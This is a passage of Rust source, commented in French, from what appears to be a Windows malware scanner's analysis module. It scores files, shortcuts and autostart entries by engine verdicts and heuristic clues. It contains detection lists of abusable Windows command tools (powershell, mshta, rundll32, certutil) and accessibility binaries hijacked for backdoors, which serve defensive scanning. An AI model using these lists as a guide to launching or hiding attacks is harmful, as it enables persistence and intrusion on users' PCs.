//! L'analyse : où regarder, quoi ouvrir, comment conclure.
//!
//! Trois regards se complètent : le moteur de l'antivirus du PC sur le contenu de chaque
//! fichier, nos indices sur ce qui cherche à tromper, et l'examen de tout ce qui se lance
//! tout seul. Rien n'est modifié ici : l'analyse ne fait que lire.

use crate::base::{Bases, Root};
use crate::clues::{self, Clue, Level, Sort, clue, trick};
use crate::disk::{self, HIDDEN, REMOTE, SYSTEM, from_wide};
use crate::engine::{Line, MOST, Verdict};
use crate::files::Sha;
use crate::format::{DAY, now};
use crate::guard::{self, Shield, State};
use crate::launch::{self, Entry, Origin};
use crate::memo::Memo;
use crate::system::{self, Drive, same};
use crate::trust::{Sign, Trust, Trusts};
use crate::vault::{self, Vault};
use crate::{lnk, pe};
use std::collections::{HashMap, HashSet};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, AtomicU8, AtomicU32, AtomicU64, Ordering};
use std::thread::ThreadId;
use std::time::{Duration, Instant};

#[derive(Clone, Debug, Default, PartialEq)]
pub enum Plan {
    /// Là où les virus arrivent et s'accrochent.
    #[default]
    Quick,
    /// Tous les disques.
    Full,
    Folder(PathBuf),
}

/// Avancement, lu par l'interface pendant que l'analyse tourne.
#[derive(Default)]
pub struct Progress {
    /// 1 : protections. 2 : ce qui se lance tout seul. 3 : programmes ouverts. 4 : fichiers.
    pub stage: AtomicU8,
    /// Fichiers croisés.
    pub seen: AtomicU64,
    /// Fichiers ouverts et examinés.
    pub checked: AtomicU64,
    pub bytes: AtomicU64,
    pub found: AtomicU64,
    /// Dossier en cours.
    pub place: Mutex<String>,
    /// Fichiers en cours d'examen : le fil qui s'en charge, le fichier, sa taille, le début.
    busy: Mutex<Vec<(ThreadId, PathBuf, u64, Instant)>>,
}

/// Un fichier annoncé à l'interface tant que son examen dure.
struct Busy<'a>(&'a Progress);

impl Drop for Busy<'_> {
    fn drop(&mut self) {
        let me = std::thread::current().id();
        self.0.busy.lock().unwrap_or_else(|e| e.into_inner()).retain(|b| b.0 != me);
    }
}

impl Progress {
    fn enter(&self, path: &Path, size: u64) -> Busy<'_> {
        self.busy.lock().unwrap_or_else(|e| e.into_inner()).push((std::thread::current().id(), path.into(), size, Instant::now()));
        Busy(self)
    }

    /// Le fichier sur lequel l'analyse attend depuis le plus longtemps : chemin, taille, secondes.
    /// L'antivirus du PC relit en entier un gros fichier qu'il ne connaît pas encore : ça peut durer.
    pub fn slowest(&self) -> Option<(PathBuf, u64, f32)> {
        let busy = self.busy.lock().unwrap_or_else(|e| e.into_inner());
        busy.iter().min_by_key(|b| b.3).map(|b| (b.1.clone(), b.2, b.3.elapsed().as_secs_f32()))
    }
}

/// Le genre d'endroit où se trouve un fichier.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Place {
    Windows,
    /// « Program Files » : y écrire demande un administrateur.
    Programs,
    Temp,
    Startup,
    /// Téléchargements, Bureau, Documents, clé USB, racine d'un disque : là où un fichier arrive.
    Delivery,
    /// Images, Vidéos, Musique.
    Media,
    /// AppData, ProgramData.
    Data,
    /// Corbeille.
    Bin,
    Other,
}

impl Place {
    /// N'importe quel programme peut y écrire sans rien demander.
    pub fn loose(self) -> bool {
        !matches!(self, Place::Windows | Place::Programs)
    }

    fn delivered(self) -> bool {
        matches!(self, Place::Delivery | Place::Temp | Place::Startup | Place::Bin)
    }
}

/// Les dossiers connus de ce PC, en minuscules, pour classer un chemin d'un coup d'œil.
pub struct Places {
    list: Vec<(String, Place)>,
}

fn key(path: &Path) -> String {
    let mut k = path.to_string_lossy().to_lowercase().replace('/', "\\");
    if !k.ends_with('\\') {
        k.push('\\');
    }
    k
}

impl Places {
    pub fn of(bases: &Bases, drives: &[Drive]) -> Places {
        let mut list = Vec::new();
        let mut add = |paths: Vec<PathBuf>, place| list.extend(paths.into_iter().filter(|p| p.is_absolute()).map(|p| (key(&p), place)));
        // Du plus précis au plus large : le premier qui correspond l'emporte.
        add(bases.of(Root::Roaming).iter().chain(&bases.of(Root::Data)).map(|d| d.join(r"Microsoft\Windows\Start Menu\Programs\Startup")).collect(), Place::Startup);
        add(bases.of(Root::Temp), Place::Temp);
        add(bases.of(Root::Windows).iter().map(|w| w.join("Temp")).collect(), Place::Temp);
        add(bases.folders.iter().take(3).cloned().collect(), Place::Delivery);
        add(bases.folders.iter().skip(3).cloned().collect(), Place::Media);
        add([Root::Local, Root::Roaming, Root::Low, Root::Data].iter().flat_map(|r| bases.of(*r)).collect(), Place::Data);
        add(bases.of(Root::Windows), Place::Windows);
        if let Some(root) = &bases.trial {
            add(vec![root.join("Programmes")], Place::Programs);
        } else {
            let env = |name: &str| std::env::var_os(name).map(PathBuf::from);
            add(["ProgramFiles", "ProgramFiles(x86)", "ProgramW6432"].iter().filter_map(|n| env(n)).collect(), Place::Programs);
            add(env("PUBLIC").into_iter().collect(), Place::Delivery);
            // Clé USB ou disque d'un autre format : tout ce qui s'y trouve vient d'ailleurs.
            add(drives.iter().filter(|d| !d.local).map(Drive::root).collect(), Place::Delivery);
        }
        Places { list }
    }

    /// Genre d'endroit des fichiers rangés directement dans `dir`.
    pub fn of_dir(&self, dir: &Path) -> Place {
        let k = key(dir);
        if k.contains("\\$recycle.bin\\") {
            return Place::Bin;
        }
        if let Some(found) = self.list.iter().find(|(prefix, _)| k.starts_with(prefix.as_str())) {
            return found.1;
        }
        // À la racine d'un disque : un fichier posé là n'appartient à aucun programme.
        if dir.parent().is_none() { Place::Delivery } else { Place::Other }
    }

    pub fn find(&self, file: &Path) -> Place {
        file.parent().map_or(Place::Other, |d| self.of_dir(d))
    }
}

#[derive(Clone, Debug, PartialEq)]
pub struct Finding {
    pub level: Level,
    pub score: u32,
    pub title: String,
    /// Fichier en cause, s'il y en a un.
    pub path: Option<PathBuf>,
    pub reasons: Vec<String>,
    pub sign: Option<Sign>,
    pub size: u64,
    pub modified: i64,
    /// Empreinte SHA-256 du fichier : son identité pour les sites d'analyse.
    pub sha: String,
    /// Site d'où Windows dit qu'il a été téléchargé.
    pub source: String,
    /// Ce qui le lance tout seul : d'où, sous quel nom, avec quelle commande.
    pub launch: Option<(Origin, String, String)>,
    pub running: bool,
    /// Réglage détourné, et où il se trouve.
    pub rule: Option<(&'static str, String)>,
    /// Le réglage peut être remis d'origine ; `true` : par un administrateur.
    pub fix: Option<bool>,
    /// Nom sous lequel l'utilisateur peut le déclarer sûr.
    pub key: String,
}

#[derive(Clone, Debug, Default, PartialEq)]
pub struct Report {
    pub plan: Plan,
    pub shields: Vec<Shield>,
    /// Nom de l'antivirus du PC.
    pub engine: String,
    /// Son moteur a répondu pendant l'analyse.
    pub engine_on: bool,
    pub findings: Vec<Finding>,
    pub seen: u64,
    pub checked: u64,
    pub bytes: u64,
    /// Lancements automatiques et programmes ouverts examinés.
    pub launches: usize,
    pub running: usize,
    /// Fichiers que Windows n'a pas laissé lire.
    pub unread: u64,
    /// Fichiers sur lesquels le moteur n'a jamais répondu : jugés sur nos seuls indices.
    pub slow: u64,
    /// Fichiers déjà vérifiés, inchangés depuis, que l'analyse rapide n'a pas rouverts.
    pub kept: u64,
    /// Éléments que l'utilisateur avait déclarés sûrs.
    pub ignored: u64,
    pub seconds: f32,
    pub stopped: bool,
    pub when: i64,
}

impl Report {
    pub fn count(&self, level: Level) -> usize {
        self.findings.iter().filter(|f| f.level == level).count()
    }
}

/// Programmes d'accessibilité et de défense : en remplacer un ouvre une porte dérobée ou désarme le PC.
const GATES: [&str; 14] = [
    "sethc.exe", "utilman.exe", "osk.exe", "magnify.exe", "narrator.exe", "displayswitch.exe", "atbroker.exe", "msmpeng.exe", "mpcmdrun.exe", "securityhealthservice.exe",
    "smartscreen.exe", "msascuil.exe", "mrt.exe", "regedit.exe",
];
/// Outils de Windows qui exécutent ce qu'on leur donne.
const RUNNERS: [&str; 12] = ["cmd", "powershell", "pwsh", "wscript", "cscript", "mshta", "rundll32", "regsvr32", "msiexec", "conhost", "forfiles", "certutil"];
/// Dossiers des logiciels frères : même auteur, même installeur, pas de signature d'éditeur.
/// Ils sont reconnus à leur inscription dans les applications installées de l'utilisateur.
/// Seuls les indices les plus faibles leur sont épargnés : le moteur les examine comme les autres.
fn siblings(bases: &Bases) -> Vec<String> {
    let Ok(root) = bases.key(false, r"Software\Microsoft\Windows\CurrentVersion\Uninstall") else { return Vec::new() };
    let homes: Vec<String> = bases.of(Root::Local).iter().map(|l| key(&l.join("Programs"))).collect();
    let sibling = |id: String| {
        let k = root.open_subkey(&id).ok()?;
        let text = |name: &str| k.get_value::<String, _>(name).unwrap_or_default();
        let dir = key(Path::new(text("InstallLocation").trim().trim_matches('"')));
        (text("Publisher").trim() == env!("CARGO_PKG_AUTHORS") && homes.iter().any(|h| dir.len() > h.len() && dir.starts_with(h.as_str()))).then_some(dir)
    };
    root.enum_keys().flatten().filter_map(sibling).collect()
}

/// Un fichier croisé pendant le parcours.
struct Seen<'a> {
    path: &'a Path,
    size: u64,
    attrs: u32,
    modified: i64,
    place: Place,
}

/// Ce qu'un fichier dit de lui-même, quel que soit ce qui le lance.
#[derive(Clone)]
struct Facts {
    verdict: Verdict,
    /// L'antivirus a refusé de laisser lire le fichier.
    blocked: bool,
    clues: Vec<Clue>,
    sign: Option<Sign>,
    program: bool,
    sha: String,
    source: String,
    size: u64,
    modified: i64,
    place: Place,
}

/// De quoi travailler pour un fil : sa ligne vers le moteur, son tampon de lecture.
struct Hand {
    line: Line,
    data: Vec<u8>,
}

/// Un fichier retenu pendant la lecture d'un dossier : nom, taille, attributs, date.
type Item = (PathBuf, u64, u32, i64);

enum Job {
    /// Un dossier à lire.
    Dir {
        dir: PathBuf,
        deep: bool,
        /// Dans un dossier de bibliothèques de développeur : ses milliers de .js ne sont pas des scripts Windows.
        modules: bool,
    },
    /// Quelques fichiers d'un même dossier à examiner : n'importe quel fil peut s'en charger.
    Batch { dir: std::sync::Arc<PathBuf>, place: Place, files: Vec<Item> },
}

/// Fichiers examinés d'une traite par un fil. Petit, pour qu'un gros dossier occupe tous les fils.
const BATCH: usize = 8;
/// Temps laissé au moteur pour un fichier. Large : une archive dense lui prend plus d'une minute.
const PATIENCE: Duration = Duration::from_secs(120);
/// Autant de fichiers de suite sans réponse : le moteur ne répond plus, on finit sans lui.
const GONE: u32 = 3;

struct Judge<'a> {
    bases: &'a Bases,
    places: Places,
    trusts: Trusts,
    trusted: HashSet<String>,
    siblings: Vec<String>,
    antivirus: String,
    quick: bool,
    /// Le dossier a été choisi exprès : tout y est ouvert.
    chosen: bool,
    patience: Duration,
    avoid: Vec<PathBuf>,
    progress: &'a Progress,
    stop: &'a AtomicBool,
    unread: AtomicU64,
    ignored: AtomicU64,
    slow: AtomicU64,
    kept: AtomicU64,
    memo: Memo,
    /// Fichiers de suite restés sans réponse du moteur.
    lost: AtomicU32,
    known: Mutex<HashMap<String, Option<Facts>>>,
    hands: Vec<Mutex<Option<Hand>>>,
}

/// Lit le début d'un fichier dans un tampon réutilisé.
fn read(path: &Path, size: u64, most: usize, data: &mut Vec<u8>) -> std::io::Result<()> {
    data.clear();
    data.reserve((size as usize).min(most));
    vault::open(path)?.take(most as u64).read_to_end(data).map(|_| ())
}

/// Texte d'un script, qu'il soit écrit sur un ou deux octets par lettre.
fn text(d: &[u8]) -> String {
    let d = &d[..d.len().min(2 << 20)];
    if d.starts_with(&[0xFF, 0xFE]) || (d.len() >= 4 && d[1] == 0 && d[3] == 0) {
        String::from_utf16_lossy(&d.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>())
    } else {
        String::from_utf8_lossy(d).into_owned()
    }
}

/// D'où Windows dit que le fichier vient : (venu d'internet, site).
fn zone(path: &Path) -> (bool, String) {
    let mut name = path.as_os_str().to_owned();
    name.push(":Zone.Identifier");
    let Ok(bytes) = std::fs::read(&name) else { return (false, String::new()) };
    let text = String::from_utf8_lossy(&bytes[..bytes.len().min(4096)]).into_owned();
    let get = |key: &str| text.lines().find_map(|l| l.trim().strip_prefix(key));
    let web = get("ZoneId=").is_some_and(|z| matches!(z.trim(), "3" | "4"));
    let site = get("HostUrl=").or_else(|| get("ReferrerUrl=")).and_then(|u| u.split("://").nth(1)).map(|u| u.split(['/', ':', '?']).next().unwrap_or("").to_owned());
    (web, site.unwrap_or_default())
}

fn sha_of(data: &[u8]) -> String {
    Sha::new().filter(|s| s.feed(data)).and_then(Sha::end).map(|h| vault::hex(&h)).unwrap_or_default()
}

fn sorted(mut clues: Vec<Clue>) -> Vec<String> {
    clues.sort_by(|a, b| b.weight.cmp(&a.weight));
    let mut out: Vec<String> = Vec::new();
    for c in clues {
        if !out.contains(&c.text) {
            out.push(c.text);
        }
    }
    out
}

impl Judge<'_> {
    fn stopped(&self) -> bool {
        self.stop.load(Ordering::Relaxed)
    }

    fn sibling(&self, path: &Path) -> bool {
        let k = key(path);
        self.siblings.iter().any(|s| k.starts_with(s.as_str()))
    }

    /// Prête au fil `id` sa ligne vers le moteur et son tampon.
    fn with<R>(&self, id: usize, work: impl FnOnce(&mut Line, &mut Vec<u8>) -> R) -> R {
        let mut slot = self.hands[id % self.hands.len()].lock().unwrap_or_else(|e| e.into_inner());
        let hand = slot.get_or_insert_with(|| Hand { line: Line::open(self.bases.trial.is_some()), data: Vec::new() });
        let out = work(&mut hand.line, &mut hand.data);
        // Un très gros fichier ne doit pas laisser derrière lui un tampon géant.
        if hand.data.capacity() > 8 << 20 {
            hand.data = Vec::new();
        }
        out
    }

    /// Faut-il ouvrir ce fichier ? Décidé sur son nom seul, sans le toucher.
    fn wanted(&self, name: &str, size: u64, recent: bool, place: Place, modules: bool) -> bool {
        if size == 0 {
            return false;
        }
        let ext = clues::extension(name);
        // Une analyse rapide laisse les vieux documents : ils étaient déjà là aux analyses d'avant.
        let fresh = !self.quick || recent;
        match clues::sort(&ext) {
            Sort::Program => true,
            Sort::Script => ext != "js" || (place.delivered() && !modules),
            Sort::Link => place.delivered(),
            Sort::Archive | Sort::Office => match place {
                _ if self.chosen => true,
                p if p.delivered() => fresh,
                // Les caches d'installeurs gardent des milliers de vieilles archives, que le moteur
                // met parfois plus d'une minute à déballer : seules les récentes y sont ouvertes.
                Place::Data => !self.quick && recent,
                p => p.loose() && !self.quick,
            },
            Sort::Plain | Sort::Other => place.delivered() && fresh && size >= 1024 && !modules,
        }
    }

    /// Demande son avis au moteur. `None` : l'analyse s'arrête, ou il n'a jamais répondu ;
    /// `data` est alors vide.
    fn ask(&self, line: &mut Line, data: &mut Vec<u8>, path: &Path) -> Option<Verdict> {
        // Un moteur qui ne répond plus du tout n'est plus interrogé : on finit sur nos propres contrôles.
        if self.lost.load(Ordering::Relaxed) >= GONE {
            return Some(Verdict::Unknown);
        }
        let verdict = line.check(data, path, self.patience, self.stop);
        match verdict {
            Some(_) => self.lost.store(0, Ordering::Relaxed),
            None if self.stopped() => {}
            None => {
                self.lost.fetch_add(1, Ordering::Relaxed);
                self.slow.fetch_add(1, Ordering::Relaxed);
            }
        }
        verdict
    }

    /// Lit un fichier, le montre au moteur et relève ses indices. `close` : regardé de près,
    /// parce qu'il se lance tout seul ou tourne en ce moment.
    fn facts(&self, line: &mut Line, f: &Seen, data: &mut Vec<u8>, close: bool) -> Option<Facts> {
        let name = f.path.file_name()?.to_string_lossy().into_owned();
        let ext = clues::extension(&name);
        let sort = clues::sort(&ext);
        let mut facts = Facts { verdict: Verdict::Unknown, blocked: false, clues: Vec::new(), sign: None, program: false, sha: String::new(), source: String::new(), size: f.size, modified: f.modified, place: f.place };
        let sniff = !close && matches!(sort, Sort::Plain | Sort::Other);
        let _busy = self.progress.enter(f.path, f.size);
        let mut got = read(f.path, f.size, if sniff { 4096 } else { MOST }, data);
        if got.is_ok() && sniff {
            if !pe::is_program(data) {
                return None;
            }
            got = read(f.path, f.size, MOST, data);
        }
        if let Err(e) = got {
            // 225 et 226 : l'antivirus du PC connaît ce fichier et interdit de l'ouvrir.
            if matches!(e.raw_os_error(), Some(225) | Some(226)) {
                facts.blocked = true;
                facts.verdict = Verdict::Bad;
                return Some(facts);
            }
            self.unread.fetch_add(1, Ordering::Relaxed);
            return None;
        }
        self.progress.checked.fetch_add(1, Ordering::Relaxed);
        self.progress.bytes.fetch_add(data.len() as u64, Ordering::Relaxed);
        facts.verdict = match self.ask(line, data, f.path) {
            Some(verdict) => verdict,
            None if self.stopped() => return None,
            // Resté sans réponse : le fichier est relu, pour nos propres contrôles.
            None => {
                read(f.path, f.size, MOST, data).ok()?;
                Verdict::Unknown
            }
        };
        let is_pe = pe::is_program(data);
        facts.program = sort == Sort::Program || is_pe;
        let mut found = clues::name(&name);
        let hidden = f.attrs & (HIDDEN | SYSTEM) == HIDDEN | SYSTEM;
        if is_pe && sort != Sort::Program && ext != "tmp" && sort != Sort::Other {
            found.push(trick(55, format!("C'est un programme, caché derrière une extension de fichier ordinaire (.{ext})")));
        }
        if facts.program {
            if let Some(parsed) = pe::parse(data, f.size) {
                found.extend(clues::program(&parsed, f.size).into_iter().filter(|c| c.weight > 12 || !self.sibling(f.path)));
            }
            if hidden && f.place.loose() {
                found.push(clue(25, "Caché comme un fichier de Windows, alors qu'il n'en est pas un"));
            }
        }
        if (facts.program || sort == Sort::Script) && clues::RARE.contains(&ext.as_str()) && matches!(f.place, Place::Delivery | Place::Temp | Place::Bin) {
            found.push(clue(25, format!("Type de fichier (.{ext}) rare chez les logiciels honnêtes, courant dans les pièges")));
        }
        if sort == Sort::Script && !is_pe && (close || f.place.loose()) {
            found.extend(clues::script(&text(data)));
        }
        if sort == Sort::Link
            && let Some(link) = lnk::parse(data)
        {
            let command = format!("\"{}\" {}", link.target, link.args);
            let mut inside = clues::command(&command);
            let runner = RUNNERS.contains(&clues::tool(&link.target).as_str());
            if link.args.chars().filter(|c| c.is_whitespace()).count() >= 100 {
                inside.push(trick(40, "Ses vrais arguments sont repoussés derrière des centaines d'espaces, pour ne pas apparaître dans ses propriétés"));
            }
            if runner && zone(f.path).0 {
                inside.push(clue(30, "Raccourci venu d'internet qui lance un outil de commande au lieu d'ouvrir un document"));
            }
            if runner && link.minimized && !inside.is_empty() {
                inside.push(clue(10, "S'ouvre réduit, pour que sa fenêtre ne se voie pas"));
            }
            found.extend(inside);
        }
        // La signature coûte cher à vérifier : seulement quand elle peut changer la conclusion.
        let weight: u32 = found.iter().map(|c| c.weight).sum();
        let named = facts.program && (close || f.place != Place::Other && f.place.loose());
        let stolen = if named && f.place != Place::Windows { clues::masquerade(&name) } else { None };
        if facts.program && (close || weight > 0 || stolen.is_some() || facts.verdict == Verdict::Bad) {
            let sign = self.trusts.of(f.path);
            match sign.trust {
                Trust::Broken => found.push(clue(40, format!("A été modifié après avoir été signé par {}", if sign.maker.is_empty() { "son éditeur" } else { &sign.maker }))),
                Trust::Refused => found.push(clue(50, format!("Signé avec un certificat que Windows refuse ({})", sign.maker))),
                _ => {}
            }
            if sign.trust != Trust::Windows {
                found.extend(stolen);
            }
            if !sign.good() && ext == "exe" && f.place.loose() && (close || weight >= 20) && system::version_info(f.path).1.to_lowercase().contains("microsoft") {
                found.push(clue(30, "Se dit de Microsoft, mais ne porte pas sa signature"));
            }
            if !sign.good() && !close && weight >= 20 && f.place.loose() {
                found.push(clue(10, "Aucune signature d'éditeur reconnue"));
            }
            facts.sign = Some(sign);
        }
        if facts.verdict == Verdict::Bad || !found.is_empty() {
            facts.sha = if data.len() as u64 >= f.size { sha_of(data) } else { vault::sha256(f.path).unwrap_or_default() };
            facts.source = zone(f.path).1;
        }
        facts.clues = found;
        Some(facts)
    }

    /// Conclut sur un fichier : ce qu'il dit de lui-même, plus ce que le contexte ajoute.
    fn conclude(&self, path: &Path, facts: &Facts, mut context: Vec<Clue>, launch: Option<&Entry>, running: bool) -> Option<Finding> {
        let trust = facts.sign.as_ref().map_or(Trust::Unsigned, |s| s.trust);
        context.extend(facts.clues.iter().cloned());
        let score = clues::rate(&context, trust);
        let level = if facts.verdict == Verdict::Bad { Level::Danger } else { clues::level(score)? };
        // L'empreinte nomme le fichier : pour le déclarer sûr, ou le retrouver sur un site d'analyse.
        let sha = if facts.sha.is_empty() { vault::sha256(path).unwrap_or_default() } else { facts.sha.clone() };
        let name = if sha.is_empty() { format!("fichier:{}", key(path)) } else { sha.clone() };
        if self.trusted.contains(&name) {
            self.ignored.fetch_add(1, Ordering::Relaxed);
            return None;
        }
        let mut reasons = sorted(context);
        if facts.blocked {
            reasons.insert(0, format!("{} le reconnaît comme dangereux et interdit de l'ouvrir : il s'en occupe déjà", self.antivirus));
        } else if facts.verdict == Verdict::Bad {
            reasons.insert(0, format!("Reconnu comme dangereux par {}", self.antivirus));
        }
        self.progress.found.fetch_add(1, Ordering::Relaxed);
        Some(Finding {
            level,
            score: if level == Level::Danger { 100 } else { score },
            title: path.file_name().unwrap_or_default().to_string_lossy().into_owned(),
            path: Some(path.into()),
            reasons,
            sign: facts.sign.clone(),
            size: facts.size,
            modified: facts.modified,
            sha,
            source: facts.source.clone(),
            launch: launch.map(|e| (e.origin, e.name.clone(), e.command.clone())),
            running,
            rule: None,
            fix: None,
            key: name,
        })
    }

    /// Les faits d'un fichier regardé de près, gardés : un même programme sert souvent plusieurs fois.
    fn close_facts(&self, line: &mut Line, data: &mut Vec<u8>, path: &Path) -> Option<Facts> {
        let k = key(path);
        if let Some(known) = self.known.lock().unwrap_or_else(|e| e.into_inner()).get(&k) {
            return known.clone();
        }
        use std::os::windows::fs::MetadataExt;
        let facts = path.metadata().ok().filter(|m| m.is_file()).and_then(|m| {
            let seen = Seen { path, size: m.file_size(), attrs: m.file_attributes(), modified: m.last_write_time() as i64, place: self.places.find(path) };
            self.facts(line, &seen, data, true)
        });
        // Une analyse arrêtée en plein examen n'a rien appris de ce fichier.
        if !self.stopped() {
            self.known.lock().unwrap_or_else(|e| e.into_inner()).insert(k, facts.clone());
        }
        facts
    }

    /// Juge ce qui se lance tout seul : la commande, puis le fichier qu'elle met en route.
    fn launch(&self, line: &mut Line, data: &mut Vec<u8>, e: &Entry) -> Option<Finding> {
        // Coupé dans la liste « Démarrage » : il ne se lance plus, seul son fichier reste à regarder.
        let cut = match e.origin {
            Origin::Run(source) | Origin::Folder(source) => !crate::startup::is_on(self.bases, source, &e.name),
            _ => false,
        };
        let mut context = if cut { Vec::new() } else { clues::command(&e.command) };
        let replaced = e.name.to_lowercase();
        match e.origin {
            Origin::Debugger if GATES.contains(&replaced.as_str()) => {
                context.push(trick(65, format!("Se lance à la place de « {} » : une façon connue d'ouvrir une porte dérobée ou de désarmer le PC", e.name)));
            }
            Origin::Debugger => context.push(clue(15, format!("Se lance à la place de « {} »", e.name))),
            Origin::Logon => context.push(clue(40, "Ajouté aux réglages d'ouverture de session de Windows, là où rien ne s'installe d'ordinaire")),
            Origin::AppInit => context.push(clue(35, "Chargé de force dans presque tous les programmes")),
            Origin::Prompt => context.push(clue(25, "Se lance en douce à chaque ouverture d'une invite de commandes")),
            _ => {}
        }
        // Un outil de Windows n'est qu'un porteur : c'est ce qu'il exécute qui compte.
        // Sur un faux PC, les fichiers du faux Windows tiennent lieu de fichiers signés.
        let tool = e.program.as_ref().is_some_and(|p| self.places.find(p) == Place::Windows && (self.bases.trial.is_some() || self.trusts.of(p).trust == Trust::Windows));
        let subject = if tool { e.payload.as_ref() } else { e.program.as_ref() };
        let Some(path) = subject else {
            if cut {
                return None;
            }
            // Pas de fichier à examiner : seule la commande peut alerter.
            let score = clues::rate(&context, Trust::Unsigned);
            let level = clues::level(score)?;
            let key = format!("commande:{}", sha_of(e.command.as_bytes()));
            if self.trusted.contains(&key) {
                self.ignored.fetch_add(1, Ordering::Relaxed);
                return None;
            }
            self.progress.found.fetch_add(1, Ordering::Relaxed);
            let launch = Some((e.origin, e.name.clone(), e.command.clone()));
            return Some(Finding { level, score, title: e.name.clone(), path: None, reasons: sorted(context), sign: None, size: 0, modified: 0, sha: String::new(), source: String::new(), launch, running: false, rule: None, fix: None, key });
        };
        let facts = self.close_facts(line, data, path)?;
        let good = facts.sign.as_ref().is_some_and(Sign::good);
        if facts.program && !good && !cut && !self.sibling(path) {
            if facts.place == Place::Temp {
                context.push(clue(45, "Se lance tout seul depuis un dossier temporaire, sans signature d'éditeur"));
            } else if facts.place.loose() {
                context.push(clue(30, "Se lance tout seul, sans signature d'éditeur, depuis un dossier que n'importe quel programme peut modifier"));
            }
            if e.hidden {
                context.push(clue(15, "Sa tâche planifiée est cachée"));
            }
        }
        self.conclude(path, &facts, context, (!cut).then_some(e), false)
    }

    /// Juge un programme ouvert en ce moment.
    fn running(&self, line: &mut Line, data: &mut Vec<u8>, path: &Path) -> Option<Finding> {
        let facts = self.close_facts(line, data, path)?;
        let mut context = Vec::new();
        let good = facts.sign.as_ref().is_some_and(Sign::good);
        if !good && matches!(facts.place, Place::Temp | Place::Bin) {
            context.push(clue(30, "Tourne en ce moment depuis un dossier temporaire, sans signature d'éditeur"));
        }
        self.conclude(path, &facts, context, None, true)
    }

    fn enters(&self, child: &Path, low: &str) -> bool {
        if low == "system volume information" || self.avoid.iter().any(|a| same(a, child)) {
            return false;
        }
        // WinSxS : les mêmes fichiers que System32, comptés deux fois.
        !(low == "winsxs" && child.parent().is_some_and(|p| self.places.of_dir(p) == Place::Windows))
    }

    fn walk(&self, roots: Vec<Job>, out: &Mutex<Vec<Finding>>) {
        let recent = now() - 180 * DAY;
        disk::pool(roots, self.hands.len(), self.stop, |id, job, buffer, more| {
            let (dir, deep, modules) = match job {
                Job::Batch { dir, place, files } => {
                    for (name, size, attrs, modified) in files {
                        if self.stopped() {
                            return;
                        }
                        let path = dir.join(name);
                        // Relevé avant la lecture : si le fichier change pendant l'examen, il sera rouvert la prochaine fois.
                        let stamp = disk::stamp(&path);
                        if self.quick && stamp.is_some_and(|s| self.memo.fresh(&path, s)) {
                            self.kept.fetch_add(1, Ordering::Relaxed);
                            continue;
                        }
                        let seen = Seen { path: &path, size, attrs, modified, place };
                        let facts = self.with(id, |line, data| self.facts(line, &seen, data, false));
                        let finding = facts.as_ref().and_then(|facts| self.conclude(&path, facts, Vec::new(), None, false));
                        if let Some(stamp) = stamp.filter(|_| !self.stopped()) {
                            // Seul un fichier vu par le moteur, sans le moindre indice, est retenu comme vérifié.
                            let clean = finding.is_none() && facts.as_ref().is_some_and(|f| f.verdict == Verdict::Clean && f.clues.is_empty());
                            self.memo.note(&path, clean.then_some(stamp));
                        }
                        if let Some(f) = finding {
                            out.lock().unwrap_or_else(|e| e.into_inner()).push(f);
                        }
                    }
                    return;
                }
                Job::Dir { dir, deep, modules } => (dir, deep, modules),
            };
            let place = self.places.of_dir(&dir);
            let mut files: Vec<Item> = Vec::new();
            let mut count = 0u64;
            let _ = disk::read_dir(&dir, buffer, &mut |e| {
                // Ni lien, ni fichier resté en ligne : le lire le téléchargerait.
                if e.is_link() || e.attrs & REMOTE != 0 {
                    return true;
                }
                let name = from_wide(e.name);
                let text = name.to_string_lossy();
                if e.is_dir() {
                    let low = text.to_lowercase();
                    let child = dir.join(&name);
                    if deep && self.enters(&child, &low) {
                        more.push(Job::Dir { dir: child, deep: true, modules: modules || low == "node_modules" });
                    }
                    return true;
                }
                count += 1;
                if self.wanted(&text, e.size, e.modified.max(e.created) >= recent, place, modules) {
                    files.push((name, e.size, e.attrs, e.modified));
                }
                true
            });
            self.progress.seen.fetch_add(count, Ordering::Relaxed);
            if id == 0 || !files.is_empty() {
                *self.progress.place.lock().unwrap_or_else(|e| e.into_inner()) = dir.to_string_lossy().into_owned();
            }
            let dir = std::sync::Arc::new(dir);
            while !files.is_empty() {
                let rest = files.split_off(files.len().min(BATCH));
                more.push(Job::Batch { dir: dir.clone(), place, files: std::mem::replace(&mut files, rest) });
            }
        });
    }

    fn roots(&self, plan: &Plan, drives: &[Drive]) -> Vec<Job> {
        let mut roots: Vec<(PathBuf, bool)> = match plan {
            Plan::Folder(dir) => vec![(dir.clone(), true)],
            Plan::Full => match &self.bases.trial {
                Some(root) => vec![(root.clone(), true)],
                None => drives.iter().map(|d| (d.root(), true)).collect(),
            },
            Plan::Quick => {
                let b = self.bases;
                let mut roots: Vec<(PathBuf, bool)> = b.folders.iter().cloned().map(|f| (f, true)).collect();
                for root in [Root::Local, Root::Roaming, Root::Low, Root::Data, Root::Temp] {
                    roots.extend(b.of(root).into_iter().map(|d| (d, true)));
                }
                roots.extend(b.of(Root::Windows).into_iter().map(|w| (w.join("Temp"), true)));
                if b.trial.is_none() {
                    roots.extend(std::env::var_os("PUBLIC").map(|p| (p.into(), true)));
                    for d in drives {
                        // Clé USB : en entier. Disque interne : ce qui traîne à sa racine, et sa corbeille.
                        roots.push((d.root(), !d.local));
                        roots.push((d.root().join("$Recycle.Bin"), true));
                    }
                }
                roots
            }
        };
        roots.retain(|r| r.0.is_dir());
        // Un dossier déjà contenu dans un autre serait parcouru deux fois.
        let all = roots.clone();
        let covered = |i: usize, dir: &Path| all.iter().enumerate().any(|(j, (other, deep))| j != i && *deep && (system::below(dir, other) || (j < i && same(dir, other))));
        roots.into_iter().enumerate().filter(|(i, r)| !covered(*i, &r.0)).map(|(_, (dir, deep))| Job::Dir { dir, deep, modules: false }).collect()
    }
}

/// Réunit ce qui a été trouvé deux fois sur le même fichier : au démarrage, ouvert, sur le disque.
fn merge(all: Vec<Finding>) -> Vec<Finding> {
    let mut out: Vec<Finding> = Vec::new();
    for f in all {
        let twin = f.path.as_ref().and_then(|p| out.iter_mut().find(|o| o.path.as_ref().is_some_and(|q| same(p, q))));
        let Some(o) = twin else {
            out.push(f);
            continue;
        };
